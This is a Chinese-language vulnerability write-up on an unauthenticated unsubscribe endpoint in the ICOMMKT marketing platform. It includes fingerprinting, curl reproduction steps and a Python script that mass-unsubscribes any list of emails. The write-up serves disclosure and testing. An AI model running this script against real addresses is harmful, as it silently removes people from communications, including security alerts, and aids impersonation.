# ICOMMKT 退订端点无鉴权：base64(email) 即唯一凭据

## 指纹 / 发现

- 品牌方白标子域（本例 `www.ar.<TARGET_DOMAIN>` 与 `www.em.<TARGET_DOMAIN>`，同一租户）CNAME → `*.icommarketing.com`（第三方邮件营销 SaaS，西班牙语区常见）。
- 页面为 ASP.NET WebForms：响应头 `server: ICOMMKT`，响应体含 `__VIEWSTATE` / `__VIEWSTATEGENERATOR`，`<title>Removido</title>`，提交按钮名 `bAceptar`。
- 退订 URL 形态（来自任一真实活动邮件页脚）：

```
https://www.<sub>.<TARGET_DOMAIN>/Uns/<clientB64>/<typeB64>/<campaignB64>/<idB64>/<emailB64>/RVNQ
```

实测段值样例（平台侧固定值，非客户信息）：

| 段 | base64 | 明文含义 |
|---|---|---|
| clientB64 | `MTg3Ng==` | 1876（营销平台侧租户/客户号） |
| typeB64 | `cmVndWxhcg==` | regular |
| campaignB64 | `MTkxMjUxMA==` | 1912510 |
| idB64 | `MzY4MzkwOQ==` | 3683909 |
| 尾段 | `RVNQ` | ESP |

关键点：`emailB64` 是路径里**唯一**的可变凭证，没有 HMAC 签名、没有 token、没有与收件人会话的绑定，服务端也不校验该邮箱是否真实存在 / 是否在该活动名单内。

## 多资产复用（同一租户的不同白标域）

同一 client 号（1876）在多个品牌子域上共用同一套退订逻辑，**换子域不改打法**：

- `www.ar.<TARGET_DOMAIN>` —— 首次实证（finding #1116）。
- `www.em.<TARGET_DOMAIN>` —— 二次实证（finding #1117），5/5 不存在邮箱批量成功；本域此前只单独收口过 VIEWSTATE MAC / trace / padding oracle 一类发现，从未覆盖「退订无鉴权」。

租户对应确认方法：把 client 段换成 1875/1876/1877 等，GET 后看正文是否引用 `headers_paginas_clientes/<id>.gif`，该 gif 200 且内容为品牌页头即代表租户匹配（1876.gif ≈ 2473B）。campaign / id 段可取自任一本域或 Wayback 存档的同类活动 URL，跨域复用也能落地。

## 复现步骤

### 0) 准备

```bash
T=https://www.<sub>.<TARGET_DOMAIN>
P="/Uns/MTg3Ng==/cmVndWxhcg==/MTkxMjUxMA==/MzY4MzkwOQ=="   # 换成真实活动链接里的四段
EMAIL='probe.test@example.invalid'                            # 定性用一个不存在的地址
EMAIL_B64=$(printf '%s' "$EMAIL" | base64 -w0)
```

> 本机有 fake-ip / 企业代理时必须 `curl --noproxy '*'`（或 requests `trust_env=False`），否则会拿到代理页造成假 200。

### 1) GET：确认服务端为任意邮箱实时签发有效表单

```bash
curl -sS --noproxy '*' -c cj.txt -b cj.txt -o step1.html \
  -w '%{http_code} %{size_download}\n' "$T$P/$EMAIL_B64/RVNQ"
```

实测回显：`200 6465`（ar）/ `200 6560`（em），正文含

```html
<title>Removido</title>
<form method="post" action="/Uns/.../<emailB64>/RVNQ" id="Form2">
  <input type="hidden" name="__VIEWSTATE" value="<576 字符，服务端按任意邮箱现签>" />
  <input type="hidden" name="__VIEWSTATEGENERATOR" value="0B5EA8AB" />
  <input type="submit" name="bAceptar" value="CANCELAR SUSCRIPCIÓN" />
</form>
```

`__VIEWSTATE` 能为一个不存在的邮箱正常签发，本身就说明「邮箱即凭据、归属不校验」。

### 2) POST：无 token / 无 CSRF 完成写操作

```bash
VS=$(python3 -c "import re;h=open('step1.html',encoding='utf-8',errors='ignore').read();print(re.search(r'name=\"__VIEWSTATE\"[^>]*value=\"([^\"]*)\"',h).group(1))")

curl -sS --noproxy '*' -c cj.txt -b cj.txt -o step2.html \
  -w '%{http_code} %{size_download}\n' \
  -X POST "$T$P/$EMAIL_B64/RVNQ" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "__VIEWSTATE=$VS" \
  --data-urlencode '__VIEWSTATEGENERATOR=0B5EA8AB' \
  --data-urlencode 'bAceptar=CANCELAR SUSCRIPCIÓN'
```

实测回显：`200 7149`（ar）/ `200 7224`（em），正文可见

> Confirmamos que a partir de este momento su dirección de correo electrónico ha sido removida de nuestras listas y Ud dejara de recibir nuestras comunicaciones ... （品牌署名）

### 3) 批量（自控清单时使用）

```python
#!/usr/bin/env python3
import base64, re, time, sys
import requests

T   = "https://www.<sub>.<TARGET_DOMAIN>"
P   = "/Uns/MTg3Ng==/cmVndWxhcg==/MTkxMjUxMA==/MzY4MzkwOQ=="
OK  = ("ha sido removida", "dejara de recibir", "removida de nuestras listas")

s = requests.Session()
s.trust_env = False          # 等效 --noproxy '*'
s.headers["User-Agent"] = "Mozilla/5.0"

def b64(x): return base64.b64encode(x.encode()).decode()

for email in [l.strip() for l in open(sys.argv[1]) if l.strip()]:
    url = f"{T}{P}/{b64(email)}/RVNQ"
    r1 = s.get(url, timeout=20)
    m = re.search(r'name="__VIEWSTATE"[^>]*value="([^"]*)"', r1.text)
    if not m:
        print("NO_VIEWSTATE", email, r1.status_code, len(r1.content)); continue
    r2 = s.post(url, timeout=20, data={
        "__VIEWSTATE": m.group(1),
        "__VIEWSTATEGENERATOR": "0B5EA8AB",
        "bAceptar": "CANCELAR SUSCRIPCIÓN",
    })
    hit = any(k in r2.text for k in OK)
    print("REMOVED" if hit else "FAIL", email, r2.status_code, len(r2.content))
    time.sleep(1)
```

实测批量结果（em 域）：`batch.a/batch.b/batch.c/victim2.test @example.invalid` 与 probe 共 5 条，5/5 GET 200（6548~6568B）→ POST 200（7216~7236B），每次均命中 removal 文案。

## 判据

| 阶段 | 成立 | 不成立 |
|---|---|---|
| GET | 200 且含 `__VIEWSTATE` + `bAceptar`（server: ICOMMKT） | 404 / 通用营销首页 / 无隐藏域 |
| POST | 200 且正文出现「removida ... dejara de recibir」 | 302 → errorpage.aspx（ViewState MAC 失败）；或 200 但无成功文案 |
| 有效性 | 同一路径换任意邮箱均能走完两步 | 需要额外 token/短信确认 |

只看 HTTP 200 会误判：必须匹配成功文案。

## 常见失败原因

- 走了代理 / fake-ip → 代理页的假 200，文案不匹配即排除。
- `__VIEWSTATE` 被 HTML 转义或截断 → 服务端 302 到 `errorpage.aspx?aspxerrorpath=/unsubscribe.aspx`（ViewState MAC 校验失败），重新 GET 取原值，不做二次转义。
- `campaign` / `id` 段过期或被轮换 → 404 或落到通用页，换用近期活动邮件里的段值，跨白标域复用亦可。
- `client` 段与目标租户不符 → 页面页头 gif（`headers_paginas_clientes/<id>.gif`）不是目标品牌，换 client 号。
- 平台侧对 POST 做了二次确认（个别配置）→ GET 页会出现验证码字段，此时该实例不具备本缺陷。

## 负面对照（同主机其他参数确有防护）

```
GET https://www.<sub>.<TARGET_DOMAIN>/click2.aspx?link=https://example.org
→ 403  Forbidden - Invalid or tampered link
```

即点击追踪的 `link` 参数有防篡改校验（真实活动参数可正常 302 到品牌帮助页并带 `icomm_e=<token>`），未授权点仅存在于退订路径——探测时可用此对照证明「不是整个平台都没鉴权」。

```
POST 退订路径，__VIEWSTATE 改为伪造值
→ 302 https://www.<sub>.<TARGET_DOMAIN>/errorpage.aspx?aspxerrorpath=/unsubscribe.aspx
```

说明 ViewState MAC 确实强制，唯一门槛是「拿到该邮箱的合法 VIEWSTATE」，而匿名 GET 可为任意邮箱领取，故此门槛不成立。

## 影响与边界

- 影响：匿名者可对任意已知邮箱执行「通讯抑制」——把员工/客户从品牌通讯名单静默移除，后续风控提醒、异常登录通知、钓鱼预警类群发收不到；也可反向用于社工（先退订再冒充官方补发）。
- 边界：仅变更订阅状态，不改账号、不读数据；只对确实在名单中的地址产生实际效果。
- 验证纪律：定性测试用 `probe.test@example.invalid` 这类绝不存在的地址，不要对真实客户邮箱动手。